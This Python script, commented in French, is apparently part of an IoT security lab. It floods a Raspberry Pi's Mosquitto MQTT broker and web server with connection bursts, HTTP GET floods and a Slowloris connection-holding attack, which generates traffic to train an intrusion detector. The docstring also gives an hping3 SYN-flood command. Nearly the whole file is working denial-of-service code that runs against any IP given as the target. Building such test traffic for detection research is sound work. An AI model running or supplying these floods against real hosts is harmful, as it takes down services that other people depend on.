#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SW1 - Flood de connexions (DoS) sur le broker MQTT et le serveur web du Pi.

A executer depuis PC1 (poste attaquant), sur un reseau de test ISOLE,
uniquement contre VOTRE propre Raspberry Pi.

Principe : ouvrir des connexions en rafale vers le broker Mosquitto (1883)
et/ou le serveur web (80/5000). Le service sature -> l'appli legitime ne
passe plus (deni de service). Le Pi doit ensuite detecter le pic (Random
Forest) et bloquer l'IP source.

Exemples :
  # Flood du broker MQTT, 200 threads, 20 s
  python attack_flood.py --target 192.168.1.50 --mode mqtt --threads 200 --duration 20

  # Flood du serveur web
  python attack_flood.py --target 192.168.1.50 --mode web --port 5000 --threads 150 --duration 20

  # Les deux en meme temps
  python attack_flood.py --target 192.168.1.50 --mode both --duration 20

  # Montee progressive : de 10 a 300 threads sur la duree (pour un joli dataset)
  python attack_flood.py --target 192.168.1.50 --mode mqtt --ramp 10:300 --duration 30

Dependances : aucune (stdlib uniquement).

Outils (etude technique SW1). L'etude cite paho-mqtt (connexions MQTT en
rafale), hping3 (flood TCP de controle) et Wireshark (mesure du debit genere).
Ce script fait le choix assume de sockets TCP bruts : il ouvre en masse des
connexions vers le broker (1883) ET le serveur web, ce qui couvre le meme
vecteur CWE-400 (epuisement de ressources) qu'un flood paho-mqtt/hping3, sans
dependance. Pour un flood TCP complementaire : hping3 -S -p 1883 --flood <IP>.
La mesure du debit cote Pi est faite par collect_features.py (equivalent
programmatique de Wireshark, qui produit directement le CSV etiquete).

Reference : SW1 -> CWE-400 / OWASP IoT I2 ; precedents DoS Mosquitto
CVE-2017-7654 et CVE-2023-0809.
"""

import argparse
import socket
import threading
import time
import sys
import urllib.request

# -------- compteurs globaux (pour le rapport de fin) ----------------------
_lock = threading.Lock()
_stats = {"ok": 0, "err": 0}
_stop = threading.Event()


def _bump(key):
    with _lock:
        _stats[key] += 1


# -------- un "worker" : ouvre des connexions en boucle --------------------
def worker_mqtt(target, port, conn_timeout):
    """Ouvre puis ferme des connexions TCP vers le broker en continu."""
    while not _stop.is_set():
        try:
            s = socket.create_connection((target, port), timeout=conn_timeout)
            _bump("ok")
            # on laisse volontairement la socket ouverte un court instant
            # pour consommer un slot de connexion cote broker
            s.close()
        except OSError:
            _bump("err")


def worker_web(target, port, conn_timeout):
    """Enchaine des requetes HTTP GET vers le serveur web."""
    url = "http://%s:%d/" % (target, port)
    while not _stop.is_set():
        try:
            with urllib.request.urlopen(url, timeout=conn_timeout) as r:
                r.read(64)   # on lit un peu pour completer l'echange
            _bump("ok")
        except Exception:
            _bump("err")


def worker_hold(target, port, conn_timeout):
    """Slowloris : ouvre une connexion, envoie un DEBUT de requete, puis la MAINTIENT
    ouverte avec des en-tetes bidon sans jamais la terminer. Chaque connexion immobilise
    un thread du serveur (ThreadingHTTPServer bloque a lire les en-tetes). A quelques
    centaines, le serveur n'a plus un seul thread libre -> il ne repond plus DU TOUT
    (deni de service total : le dashboard devient injoignable). Tres peu de ressources
    cote attaquant. C'est le vecteur CWE-400 'epuisement de ressources' a son maximum."""
    host = target.encode()
    while not _stop.is_set():
        try:
            s = socket.create_connection((target, port), timeout=conn_timeout)
            # ligne de requete complete, PUIS on n'envoie jamais la ligne vide finale
            s.sendall(b"GET /?x HTTP/1.1\r\nHost: " + host + b"\r\n")
            _bump("ok")
            while not _stop.is_set():
                s.sendall(b"X-a: b\r\n")      # en-tete bidon : la requete reste incomplete
                time.sleep(8)                 # on garde la socket vivante, thread serveur bloque
        except OSError:
            _bump("err")
            time.sleep(0.2)


# -------- gestion de la montee progressive (ramp) -------------------------
def spawn(nb, make_worker, workers):
    """Demarre nb nouveaux threads workers."""
    for _ in range(nb):
        t = threading.Thread(target=make_worker, daemon=True)
        t.start()
        workers.append(t)


def run(args):
    # Choix de la cible selon le mode
    targets = []
    if args.mode in ("mqtt", "both"):
        mqtt_port = 1883
        targets.append(lambda: worker_mqtt(args.target, mqtt_port, args.conn_timeout))
    if args.mode in ("web", "both"):
        web_port = args.port if args.port else 5000
        targets.append(lambda: worker_web(args.target, web_port, args.conn_timeout))
    if args.mode == "hold":
        hold_port = args.port if args.port else 8000
        targets.append(lambda: worker_hold(args.target, hold_port, args.conn_timeout))

    if not targets:
        print("Mode invalide.", file=sys.stderr)
        return 1

    workers = []

    # Montee progressive : --ramp debut:fin
    if args.ramp:
        start_n, end_n = (int(x) for x in args.ramp.split(":"))
        steps = max(1, int(args.duration))          # une marche par seconde
        for i in range(steps):
            if _stop.is_set():
                break
            # nb de threads vise a cette seconde (interpolation lineaire)
            target_n = int(start_n + (end_n - start_n) * (i / max(1, steps - 1)))
            current = len(workers) // len(targets)
            to_add = max(0, target_n - current)
            for make in targets:
                spawn(to_add, make, workers)
            time.sleep(1)
    else:
        # Mode constant : --threads threads par cible
        for make in targets:
            spawn(args.threads, make, workers)
        time.sleep(args.duration)

    _stop.set()
    time.sleep(0.5)
    return 0


def main():
    p = argparse.ArgumentParser(description="SW1 - Flood DoS (banc de test isole uniquement)")
    p.add_argument("--target", required=True, help="IP du Raspberry Pi cible")
    p.add_argument("--mode", default="mqtt", choices=["mqtt", "web", "both", "hold"],
                   help="mqtt=broker 1883, web=GET en rafale, both=les deux, "
                        "hold=slowloris (connexions maintenues -> serveur a terre)")
    p.add_argument("--port", type=int, default=0, help="Port du serveur web (defaut 5000)")
    p.add_argument("--threads", type=int, default=200, help="Nb de threads par cible (mode constant)")
    p.add_argument("--ramp", default="", help="Montee progressive 'debut:fin', ex. 10:300")
    p.add_argument("--duration", type=float, default=20, help="Duree de l'attaque (s)")
    p.add_argument("--conn-timeout", type=float, default=1.0, dest="conn_timeout",
                   help="Timeout par connexion (s)")
    args = p.parse_args()

    print("[SW1] Cible=%s mode=%s duree=%ss" % (args.target, args.mode, args.duration))
    print("[SW1] RAPPEL : reseau de test isole, vos propres cartes uniquement.")
    t0 = time.time()
    try:
        run(args)
    except KeyboardInterrupt:
        _stop.set()
        print("\n[SW1] Interrompu.")
    dt = time.time() - t0
    with _lock:
        ok, err = _stats["ok"], _stats["err"]
    print("[SW1] Termine en %.1fs | connexions reussies=%d echecs=%d (~%.0f conn/s)"
          % (dt, ok, err, ok / dt if dt else 0))


if __name__ == "__main__":
    main()
